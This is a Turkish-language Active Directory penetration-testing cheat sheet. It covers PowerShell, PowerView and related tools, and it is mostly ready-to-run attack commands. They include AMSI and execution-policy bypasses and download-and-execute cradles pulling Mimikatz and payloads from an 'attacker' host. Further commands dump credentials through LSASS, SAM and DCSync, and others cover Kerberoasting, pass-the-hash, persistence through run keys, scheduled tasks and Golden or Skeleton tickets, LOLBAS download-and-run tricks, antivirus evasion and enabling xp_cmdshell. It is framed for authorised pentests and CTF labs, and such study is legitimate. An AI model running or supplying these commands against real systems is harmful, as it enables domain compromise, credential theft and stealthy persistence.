# Active Directory Pentest — PowerShell ve PowerView Hızlı Başvuru Rehberi

> **Amaç:** Bu rehber yalnızca **yetkilendirilmiş** sızma testi (pentest) ve CTF ortamlarında kullanım içindir.
> İzinsiz kullanım hukuki ve cezai sorumluluk doğurabilir.

---

## İçindekiler

1. [Genel PowerShell Komutları](#1-genel-powershell-komutları)
2. [Execution Policy ve Atlatma (Bypass)](#2-execution-policy-ve-atlatma-bypass)
3. [Sistem ve Ağ Keşfi](#3-sistem-ve-ağ-keşfi)
4. [AD Keşfi (Yerleşik / Native)](#4-ad-keşfi-yerleşik--native)
5. [PowerView — Kurulum](#5-powerview--kurulum)
6. [PowerView — Domain Keşfi](#6-powerview--domain-keşfi)
7. [PowerView — Kullanıcı ve Grup Keşfi](#7-powerview--kullanıcı-ve-grup-keşfi)
8. [PowerView — Bilgisayar Keşfi](#8-powerview--bilgisayar-keşfi)
9. [PowerView — ACL ve İzin Analizi](#9-powerview--acl-ve-izin-analizi)
10. [PowerView — Güven İlişkisi (Trust) ve Forest Keşfi](#10-powerview--güven-ilişkisi-trust-ve-forest-keşfi)
11. [PowerView — GPO Keşfi](#11-powerview--gpo-keşfi)
12. [Kimlik Bilgisi Toplama (Credential Harvesting)](#12-kimlik-bilgisi-toplama-credential-harvesting)
13. [Yanal Hareket (Lateral Movement)](#13-yanal-hareket-lateral-movement)
14. [Yetki Yükseltme (Privilege Escalation)](#14-yetki-yükseltme-privilege-escalation)
15. [Kalıcılık (Persistence)](#15-kalıcılık-persistence)
16. [LOLBAS ve AV Atlatma (Bypass)](#16-lolbas-ve-av-atlatma-bypass)
17. [Active Directory Modülü ile Keşif](#17-active-directory-modülü-ile-keşif)
18. [Ayrıcalıklı Erişim ve Uzak Bağlantı (RDP / WinRM / SQL)](#18-ayrıcalıklı-erişim-ve-uzak-bağlantı-rdp--winrm--sql)

---

## 1. Genel PowerShell Komutları

```powershell
# PowerShell sürümünü kontrol et
$PSVersionTable.PSVersion

# Mevcut kullanıcı
whoami
[System.Security.Principal.WindowsIdentity]::GetCurrent().Name

# Yönetici (Admin) olup olmadığını kontrol et
([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)

# Ortam değişkenleri
Get-ChildItem Env:
$env:USERNAME
$env:USERDOMAIN
$env:COMPUTERNAME

# Mevcut dizin
Get-Location
(Get-Item .).FullName
```

---

## 2. Execution Policy ve Atlatma (Bypass)

```powershell
# Execution policy durumunu kontrol et
Get-ExecutionPolicy
Get-ExecutionPolicy -List

# Atlatma (bypass) yöntemleri
Set-ExecutionPolicy Bypass -Scope Process -Force
powershell -ExecutionPolicy Bypass -File script.ps1
powershell -ep bypass

# Kodlanmış komut (EncodedCommand) ile atlatma
$cmd = "IEX (New-Object Net.WebClient).DownloadString('http://attacker/script.ps1')"
$bytes = [System.Text.Encoding]::Unicode.GetBytes($cmd)
$encoded = [Convert]::ToBase64String($bytes)
powershell -EncodedCommand $encoded

# AMSI Bypass (test ortamında)
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)

# Belleğe (in-memory) betik yükle
IEX (New-Object Net.WebClient).DownloadString('http://attacker/PowerView.ps1')
iwr -UseBasicParsing http://attacker/script.ps1 | iex
```

---

## 3. Sistem ve Ağ Keşfi

```powershell
# Sistem bilgileri
systeminfo
Get-ComputerInfo
Get-WmiObject -Class Win32_OperatingSystem

# Ağ yapılandırması
ipconfig /all
Get-NetIPConfiguration
Get-NetIPAddress

# ARP tablosu
arp -a
Get-NetNeighbor

# Yönlendirme (Route) tablosu
route print
Get-NetRoute

# DNS
nslookup domain.local
Resolve-DnsName domain.local

# Açık portlar
netstat -ano
Get-NetTCPConnection -State Listen

# Güvenlik duvarı (Firewall) kuralları
Get-NetFirewallRule | Where-Object {$_.Enabled -eq 'True'}
netsh advfirewall show allprofiles

# Çalışan işlemler (process)
Get-Process
Get-WmiObject Win32_Process | Select Name, ProcessId, CommandLine

# Servisler
Get-Service | Where-Object {$_.Status -eq 'Running'}
Get-WmiObject Win32_Service | Select Name, StartName, State

# Zamanlanmış görevler (Scheduled Tasks)
Get-ScheduledTask | Where-Object {$_.State -ne 'Disabled'}
schtasks /query /fo LIST /v

# Yerel kullanıcılar
Get-LocalUser
net user

# Yerel gruplar
Get-LocalGroup
net localgroup

# Administrators grubu
Get-LocalGroupMember -Group "Administrators"
net localgroup administrators

# Paylaşılan klasörler
Get-SmbShare
net share

# Kurulu yazılımlar
Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\* | Select DisplayName, DisplayVersion
Get-WmiObject -Class Win32_Product | Select Name, Version
```

---

## 4. AD Keşfi (Yerleşik / Native)

```powershell
# Domain bilgileri
$env:USERDNSDOMAIN
[System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()

# LDAP sorgusu için ADSI kullanımı
$domain = New-Object System.DirectoryServices.DirectoryEntry
$searcher = New-Object System.DirectoryServices.DirectorySearcher($domain)

# Tüm kullanıcılar
$searcher.Filter = "(&(objectCategory=person)(objectClass=user))"
$searcher.FindAll()

# Domain Controller bulma
nltest /dclist:domain.local
[System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain().DomainControllers

# Domain Admins
net group "Domain Admins" /domain

# Enterprise Admins
net group "Enterprise Admins" /domain

# Parola politikası
net accounts /domain

# Domain güven ilişkileri (Trust)
nltest /domain_trusts

# Kerberos biletlerini listele
klist

# SPN'leri listele (Kerberoasting için)
setspn -T domain.local -Q */*
Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName
```

---

## 5. PowerView — Kurulum

```powershell
# GitHub'dan yükle (ağ erişimi varsa)
IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1')

# Yerel dosyadan yükle
Import-Module .\PowerView.ps1
. .\PowerView.ps1

# Yüklendiğini doğrula
Get-Command -Module PowerView
Get-Command Get-Domain
```

---

## 6. PowerView — Domain Keşfi

```powershell
# Domain bilgileri
Get-Domain
Get-Domain -Domain domain.local

# Domain Controller'lar
Get-DomainController
Get-DomainController -Domain domain.local

# Domain politikası
Get-DomainPolicy
(Get-DomainPolicy)."system access"
(Get-DomainPolicy)."kerberos policy"

# Domain SID
Get-DomainSID

# Forest bilgileri
Get-Forest
Get-ForestDomain
Get-ForestCatalog
Get-ForestDomainController
```

---

## 7. PowerView — Kullanıcı ve Grup Keşfi

```powershell
# Tüm kullanıcılar
Get-DomainUser
Get-DomainUser -Identity johndoe
Get-DomainUser | Select SamAccountName, Description, LastLogonDate

# Yönetici (Admin) kullanıcılar
Get-DomainUser -AdminCount 1

# Ön kimlik doğrulaması gerektirmeyen kullanıcılar (AS-REP Roasting)
Get-DomainUser -PreauthNotRequired
Get-DomainUser -UACFilter DONT_REQUIRE_PREAUTH

# Kerberoasting'e uygun kullanıcılar (SPN tanımlı)
Get-DomainUser -SPN
Get-DomainUser -SPN | Select SamAccountName, ServicePrincipalName

# Hiç oturum açmamış hesaplar
Get-DomainUser -LDAPFilter "(!lastlogon=*)"

# Parolası hiç süresi dolmayan hesaplar
Get-DomainUser -UACFilter PASSWORD_NEVER_EXPIRES

# Description alanında parola araması
Get-DomainUser | Where-Object {$_.description -ne $null} | Select SamAccountName, Description

# Tüm gruplar
Get-DomainGroup
Get-DomainGroup -Identity "Domain Admins"

# Grup üyeleri
Get-DomainGroupMember -Identity "Domain Admins"
Get-DomainGroupMember -Identity "Domain Admins" -Recurse

# Kullanıcının üye olduğu gruplar
Get-DomainGroup -UserName "johndoe"

# Yerel gruplar (uzak makinede)
Get-NetLocalGroup -ComputerName DC01
Get-NetLocalGroupMember -ComputerName DC01 -GroupName "Administrators"
```

---

## 8. PowerView — Bilgisayar Keşfi

```powershell
# Tüm bilgisayarlar
Get-DomainComputer
Get-DomainComputer | Select Name, OperatingSystem, LastLogonDate

# Domain Controller'lar
Get-DomainComputer -LDAPFilter "(userAccountControl:1.2.840.113556.1.4.803:=8192)"

# Aktif makineler (ping)
Get-DomainComputer -Ping

# İşletim sistemine göre filtrele
Get-DomainComputer -OperatingSystem "*Server 2019*"
Get-DomainComputer -OperatingSystem "*Windows 10*"

# Oturum bilgileri (kim nerede oturum açmış)
Get-NetSession -ComputerName DC01
Get-NetLoggedon -ComputerName DC01

# Tüm makinelerde aktif oturumlar
Get-DomainComputer | Get-NetSession
Get-DomainComputer -Ping | Invoke-StealthUserHunter

# Kullanıcıyı ağda bul
Find-DomainUserLocation -UserName "Administrator"
Find-DomainUserLocation -UserGroupIdentity "Domain Admins"

# Paylaşılan klasörler
Find-DomainShare
Find-DomainShare -CheckShareAccess
Find-InterestingDomainShareFile -Include "*.txt","*.xml","*.config","*.ini"

# Hassas dosyalar
Find-InterestingDomainShareFile -Include "*password*","*credential*","*secret*"
```

---

## 9. PowerView — ACL ve İzin Analizi

```powershell
# Nesnenin ACL kayıtlarını görüntüle
Get-DomainObjectAcl -Identity "Domain Admins" -ResolveGUIDs
Get-DomainObjectAcl -Identity "DC01" -ResolveGUIDs

# Mevcut kullanıcının sahip olduğu ACL'ler
Get-DomainObjectAcl -Identity * | Where-Object {$_.IdentityReference -match "johndoe"}

# Dikkat çekici ACL'ler (WriteDACL, GenericAll vb.)
Find-InterestingDomainAcl -ResolveGUIDs
Find-InterestingDomainAcl -ResolveGUIDs | Where-Object {$_.IdentityReferenceName -match "johndoe"}

# GenericAll yetkilerini bul
Get-DomainObjectAcl -ResolveGUIDs | Where-Object {
    $_.ActiveDirectoryRights -match "GenericAll" -and
    $_.IdentityReference -notmatch "Domain Admins|Enterprise Admins|SYSTEM"
}

# DCSync iznine sahip hesaplar
Get-DomainObjectAcl -Identity "DC=domain,DC=local" -ResolveGUIDs | Where-Object {
    $_.ObjectAceType -match "Replication-Get-Changes"
}

# Yol tabanlı (Path-based) ACL analizi
Get-PathAcl -Path "\\DC01\SYSVOL"

# AdminSDHolder
Get-DomainObjectAcl -Identity "AdminSDHolder" -ResolveGUIDs
```

---

## 10. PowerView — Güven İlişkisi (Trust) ve Forest Keşfi

```powershell
# Domain güven ilişkileri (Trust)
Get-DomainTrust
Get-DomainTrust -Domain domain.local

# Forest güven ilişkileri
Get-ForestTrust
Get-ForestTrust -Forest external.local

# Tüm domain'ler (forest içinde)
Get-ForestDomain

# Güven ilişkisi haritası (Trust Map)
Get-DomainTrustMapping

# Yabancı grup üyelikleri (cross-domain)
Get-DomainForeignGroupMember
Get-DomainForeignUser
```

---

## 11. PowerView — GPO Keşfi

```powershell
# Tüm GPO'lar
Get-DomainGPO
Get-DomainGPO | Select DisplayName, WhenCreated, WhenChanged

# Makineye uygulanan GPO'lar
Get-DomainGPO -ComputerIdentity DC01

# Kullanıcıya uygulanan GPO'lar
Get-DomainGPO -UserIdentity johndoe

# Kısıtlı gruplar (Restricted Groups — yerel yönetici atama)
Get-DomainGPOLocalGroup
Get-DomainGPOLocalGroup | Select GPODisplayName, GroupName, GroupMembers

# Kullanıcının yerel yönetici olduğu makineler
Get-DomainGPOUserLocalGroupMapping -UserIdentity johndoe

# Makinede yerel yönetici olanlar
Get-DomainGPOComputerLocalGroupMapping -ComputerIdentity DC01

# OU listesi
Get-DomainOU
Get-DomainOU | Select Name, DistinguishedName
```

---

## 12. Kimlik Bilgisi Toplama (Credential Harvesting)

```powershell
# Mimikatz (PowerShell sürümü — Invoke-Mimikatz)
IEX (New-Object Net.WebClient).DownloadString('http://attacker/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -Command '"sekurlsa::logonpasswords"'
Invoke-Mimikatz -Command '"lsadump::sam"'
Invoke-Mimikatz -Command '"lsadump::dcsync /user:krbtgt"'

# SAM dump
reg save HKLM\SAM sam.hive
reg save HKLM\SYSTEM system.hive
reg save HKLM\SECURITY security.hive

# LSA Secrets
reg query HKLM\SECURITY\Policy\Secrets

# Credential Manager
cmdkey /list
[Windows.Security.Credentials.PasswordVault,Windows.Security.Credentials,ContentType=WindowsRuntime]::new().RetrieveAll() | % { $_.RetrievePassword(); $_ }

# WiFi parolaları
netsh wlan show profiles
netsh wlan show profile name="SSID" key=clear

# Kerberoasting
Invoke-Kerberoast -OutputFormat Hashcat
Invoke-Kerberoast | fl

# AS-REP Roasting
Get-ASREPHash -UserName johndoe -Domain domain.local
Invoke-ASREPRoast -OutputFormat Hashcat

# PowerView ile Kerberoasting
Request-SPNTicket -SPN "MSSQLSvc/DC01.domain.local:1433" -Format Hashcat

# DPAPI kimlik bilgileri / SPN biletleri
Get-DomainUser | Get-DomainSPNTicket -OutputFormat Hashcat
```

---

## 13. Yanal Hareket (Lateral Movement)

```powershell
# PSSession (WinRM)
$sess = New-PSSession -ComputerName DC01
Enter-PSSession -ComputerName DC01
Invoke-Command -ComputerName DC01 -ScriptBlock {whoami}
Invoke-Command -Session $sess -ScriptBlock {ipconfig}

# Kimlik bilgisi (Credential) ile PSSession
$cred = Get-Credential
New-PSSession -ComputerName DC01 -Credential $cred

# WMI ile uzaktan komut çalıştırma
Invoke-WmiMethod -ComputerName DC01 -Class Win32_Process -Name Create -ArgumentList "calc.exe"
wmic /node:DC01 process call create "powershell.exe -ep bypass -c IEX(...)"

# PsExec (Sysinternals)
.\PsExec.exe \\DC01 -u domain\admin -p Password123 cmd.exe

# SMB ile dosya kopyalama
Copy-Item -Path .\payload.exe -Destination "\\DC01\C$\Windows\Temp\"

# Pass-the-Hash (Invoke-WMIExec)
Invoke-WMIExec -Target DC01 -Username Administrator -Hash "aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c" -Command "whoami"

# Token Impersonation (Invoke-TokenManipulation)
Invoke-TokenManipulation -ImpersonateUser -Username "domain\admin"
Invoke-TokenManipulation -CreateProcess "cmd.exe" -Username "domain\admin"

# OverPass-the-Hash
sekurlsa::pth /user:Administrator /domain:domain.local /ntlm:HASH /run:powershell.exe
```

---

## 14. Yetki Yükseltme (Privilege Escalation)

```powershell
# PowerUp (Hatalı yapılandırma taraması)
IEX (New-Object Net.WebClient).DownloadString('http://attacker/PowerUp.ps1')
Invoke-AllChecks

# Unquoted Service Paths
Get-ServiceUnquoted
Get-WmiObject Win32_Service | Where-Object {$_.PathName -match ' ' -and $_.PathName -notmatch '"'}

# Yazılabilir servis dosya yolları
Get-ModifiableServiceFile
Get-ModifiablePath

# Zayıf servis izinleri
Get-ModifiableService
Invoke-ServiceAbuse -Name "VulnerableService"

# AlwaysInstallElevated
Get-RegistryAlwaysInstallElevated
Invoke-AllChecks | Where-Object {$_.Check -match "AlwaysInstallElevated"}

# Token Privileges
whoami /priv
# SeImpersonatePrivilege → JuicyPotato / PrintSpoofer
# SeBackupPrivilege → SAM dump
# SeDebugPrivilege → Mimikatz

# UAC Bypass
Invoke-EventViewer
Invoke-FodHelperBypass
Invoke-EnvBypass

# DLL Hijacking
Find-PathDLLHijack
Find-ProcessDLLHijack
```

---

## 15. Kalıcılık (Persistence)

```powershell
# Registry Run Key
Set-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "Updater" -Value "C:\Windows\Temp\payload.exe"

# Scheduled Task
$action = New-ScheduledTaskAction -Execute "C:\Windows\Temp\payload.exe"
$trigger = New-ScheduledTaskTrigger -AtLogon
Register-ScheduledTask -TaskName "WindowsUpdate" -Action $action -Trigger $trigger -RunLevel Highest

# WMI Event Subscription
$filter = Set-WmiInstance -Namespace root\subscription -Class __EventFilter -Arguments @{
    Name = "PersistFilter"
    EventNamespace = "root\cimv2"
    QueryLanguage = "WQL"
    Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"
}

# Golden Ticket (Mimikatz)
# Invoke-Mimikatz -Command '"kerberos::golden /User:Administrator /domain:domain.local /sid:S-1-5-21-... /krbtgt:HASH /id:500 /ptt"'

# Silver Ticket
# Invoke-Mimikatz -Command '"kerberos::golden /User:Administrator /domain:domain.local /sid:S-1-5-21-... /target:DC01 /service:cifs /rc4:HASH /ptt"'

# Skeleton Key (Domain Controller üzerinde)
# Invoke-Mimikatz -Command '"misc::skeleton"' -ComputerName DC01.domain.local

# AdminSDHolder istismarı
Add-DomainObjectAcl -TargetIdentity "AdminSDHolder" -PrincipalIdentity johndoe -Rights All

# DCSync izni ver
Add-DomainObjectAcl -TargetIdentity "DC=domain,DC=local" -PrincipalIdentity johndoe -Rights DCSync
```

---

## 16. LOLBAS ve AV Atlatma (Bypass)

```powershell
# certutil ile dosya indir
certutil -urlcache -split -f http://attacker/payload.exe C:\Windows\Temp\payload.exe

# bitsadmin ile dosya indir
bitsadmin /transfer job /download /priority high http://attacker/payload.exe C:\Temp\payload.exe

# mshta ile çalıştırma
mshta http://attacker/payload.hta
mshta vbscript:Execute("CreateObject(""Wscript.Shell"").Run ""powershell -ep bypass"":close")

# regsvr32 (AppLocker bypass)
regsvr32 /s /n /u /i:http://attacker/payload.sct scrobj.dll

# rundll32
rundll32 javascript:"\..\mshtml,RunHTMLApplication ";eval("w=new%20ActiveXObject(""WScript.Shell"");w.run(""powershell"")");

# wmic
wmic process call create "powershell -ep bypass -w hidden -c IEX(...)"

# InstallUtil
InstallUtil.exe /logfile= /logtoconsole=false /U payload.exe

# Kodlanmış + sıkıştırılmış payload
$ms = New-Object IO.MemoryStream(,[Convert]::FromBase64String($b64))
IEX (New-Object IO.StreamReader(New-Object IO.Compression.GzipStream($ms,[IO.Compression.CompressionMode]::Decompress))).ReadToEnd()

# String birleştirme (İmza atlatma / Signature bypass)
$c = 'Inv'+'oke-Exp'+'ression'
& $c "whoami"

# Kapsam dışı şifreli kanal
# IEX ile HTTPS üzerinden: ServicePointManager sertifika doğrulama atlatma
[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}
IEX (New-Object Net.WebClient).DownloadString('https://attacker/script.ps1')
```

---

## 17. Active Directory Modülü ile Keşif

```powershell
# AD Modülü (Kullanıcılar, Gruplar, Bilgisayarlar, Domain Controller'lar)
Get-ADUser -Filter * | Select samaccountname
Get-ADUser -Identity "admin"
Get-ADUser -Identity "admin" -Properties "Description" -like "*pass*" | Select samaccountname, description
Get-DomainUser * | Select-Object samaccountname,description |Where-Object {$_.Description -ne $null}

Get-ADUser -Identity "admin" | Select SID
Get-ADUser -Filter 'AdminCount -eq 1' | Select samaccountname,sid
Get-ADUser -Filter 'ServicePrincipalName -ne $null' -Properties serviceprincipalname | Select samaccountname,serviceprincipalname
Get-ADUser -Filter 'PasswordNotRequired -eq $true' | Select samaccountname
Get-ADUser -Filter 'Enabled -eq $false' | Select samaccountname
Get-ADUser -Filter 'LockedOut -eq $true' | Select samaccountname
Get-ADUser -Filter 'DoesNotRequirePreAuth -eq $true' | Select samaccount

Get-ADGroup -Filter * | Select name,Distinguishedname,sid
Get-ADGroup -Filter * -Properties Description | Select name,distinguishedname,description,sid
Get-ADGroup -Filter * -Properties managedby | Select name,distinguishedname,description,sid,managedby
Get-ADGroup -Identity "Group Name" -Properties MemberOf | Select memberof
Get-ADGroup -Filter 'AdminCount -eq 1' | Select name,sid
Get-ADGroupmember -Identity "Schema Admin" | Select name,samaccountname,sid

Get-ADComputer -Filter * | Select name,distinguishedname,sid
Get-ADComputer -Filter * -Properties Description | Select name,properties
Get-ADComputer -Filter * -Properties OperatingSystem | Select name,operatingsystem
Get-ADComputer -Filter * -Properties OperatingSystemversion | Select name,operatingsystemversion
Get-ADComputer -Filter * -Properties IPv4Address | Select name,ipv4address
Get-ADDomainController -Filter * | Select name,ipv4address
Get-ADComputer -Filter 'Operatingsystem -like "*sql*"' | Select name,operatingsystem
Get-ADComputer -Filter 'ServicePrincipalName -like "*mssql*"' | Select name,serviceprincipalname
```

---

## 18. Ayrıcalıklı Erişim ve Uzak Bağlantı (RDP / WinRM / SQL)

```powershell
Import-Module .\PowerView.ps1
Import-Module .\PowerUpSQL.ps1

# CanRDP (Uzak Masaüstü Erişimi)
# Belirli bir hostta RDP izni olanları bulma
Get-NetLocalGroupMember -ComputerName ACADEMY-EA-MS01 -GroupName "Remote Desktop Users"
# Tüm domain'de GPO aracılığıyla RDP yetkisi verilmiş kullanıcılar
Get-DomainGPOUserLocalGroupMapping -LocalGroup "Remote Desktop Users" | select ObjectIdentifier, MemberName, GPODisplayName

# CanPSRemote (PowerShell Remoting / WinRM)
# Belirli bir hostta WinRM izni olanlar
Get-NetLocalGroupMember -ComputerName ACADEMY-EA-MS01 -GroupName "Remote Management Users"
# "Remote Management Users" grubunun üyelerini bulma
Get-DomainGroupMember -Identity "Remote Management Users" | select MemberName, GroupName

# Belirli bir kullanıcının tüm hostlar üzerindeki PSRemote izni
(Get-DomainComputer).dnshostname | Out-File -FilePath "hosts.txt" -Encoding ascii
Get-Content .\hosts.txt | Where-Object { $_ -ne "" } | ForEach-Object { Get-NetLocalGroupMember -ComputerName $_.Trim() -GroupName "Remote Management Users" -ErrorAction SilentlyContinue } | Where-Object { $_.MemberName -match "bdavis" }

# SQLAdmin (Veritabanı Erişimi)
# Ağdaki tüm SQL sunucularını (SPN aracılığıyla) bulma
Get-DomainUser | Where-Object {$_.serviceprincipalname -ne $null} | Select-Object samaccountname, serviceprincipalname

# SQL Admins grubunun üyelerini listeleme
Get-DomainGroupMember -Identity "SQL Admins" | select MemberName

# Belirli bir kullanıcının ağda nerede yerel yönetici (Local Admin) olduğunu bulma
Find-LocalAdminAccess -UserName "Hedef_Kullanici"

# PowerShell Remoting (WinRM) — Windows üzerinden
$password = ConvertTo-SecureString "Klmcargo2" -AsPlainText -Force
$cred = new-object System.Management.Automation.PSCredential ("INLANEFREIGHT\forend", $password)
# Oturumu başlatma
Enter-PSSession -ComputerName ACADEMY-EA-MS01 -Credential $cred
# Oturumdan çıkma
Exit-PSSession

# PowerUpSQL (Windows)
# SQL örneklerini (instance) bulma
Get-SQLInstanceDomain
# SQL sorgusu çalıştırma (sürüm kontrolü)
Get-SQLQuery -Instance "172.16.5.150,1433" -username "inlanefreight\damundsen" -password "SQL1234!" -query "Select @@version" -Verbose
# xp_cmdshell etkinleştirme
Get-SQLQuery -Instance "172.16.5.150,1433" -username "inlanefreight\damundsen" -password "SQL1234!" -query "EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;" -Verbose
```

Linux üzerinden WinRM ve SQL bağlantısı:

```bash
# Evil-WinRM — Linux üzerinden (Kali)
# Kurulum
gem install evil-winrm

# Bağlantı
evil-winrm -i 10.129.201.234 -u forend -p 'Klmcargo2'

# Impacket (Linux)
# Windows Authentication kullanarak SQL sunucusuna bağlanma
mssqlclient.py INLANEFREIGHT/DAMUNDSEN@172.16.5.150 -windows-auth
```

---

## Faydalı Araçlar ve Kaynaklar

| Araç | Kullanım Alanı | Kaynak |
|------|----------------|--------|
| **PowerView** | AD Keşfi | PowerSploit/Recon |
| **PowerUp** | Yetki Yükseltme | PowerSploit/Privesc |
| **Mimikatz** | Kimlik Bilgisi Dışa Aktarma | gentilkiwi/mimikatz |
| **BloodHound** | AD Saldırı Yolu Analizi | BloodHoundAD |
| **SharpHound** | BloodHound Veri Toplayıcı | BloodHoundAD |
| **Rubeus** | Kerberos Saldırıları | GhostPack |
| **CrackMapExec** | Ağ Taraması | byt3bl33d3r |
| **Impacket** | Protokol Saldırıları | SecureAuthCorp |
| **Covenant** | C2 Çatısı | cobbr/Covenant |

---

## Hızlı Referans

```text
AD Pentest Akışı:
1. Keşif (Enumeration)  → Get-Domain, Get-DomainUser, Get-DomainComputer
2. Kimlik Bilgileri     → Kerberoast, AS-REP Roast, Password Spray
3. Yanal Hareket        → PSSession, WMI, Pass-the-Hash
4. Yetki Yükseltme      → PowerUp, Token Abuse, GPO Abuse
5. Domain Admin Erişimi → DCSync, Golden Ticket
6. Kalıcılık            → Skeleton Key, AdminSDHolder, Registry
```

---

> **Uyarı:** Bu araçlar yalnızca **yetkilendirilmiş pentest**, **CTF** ve **laboratuvar ortamlarında** kullanılmalıdır.
> İzinsiz ağlarda kullanımı yasa dışıdır.
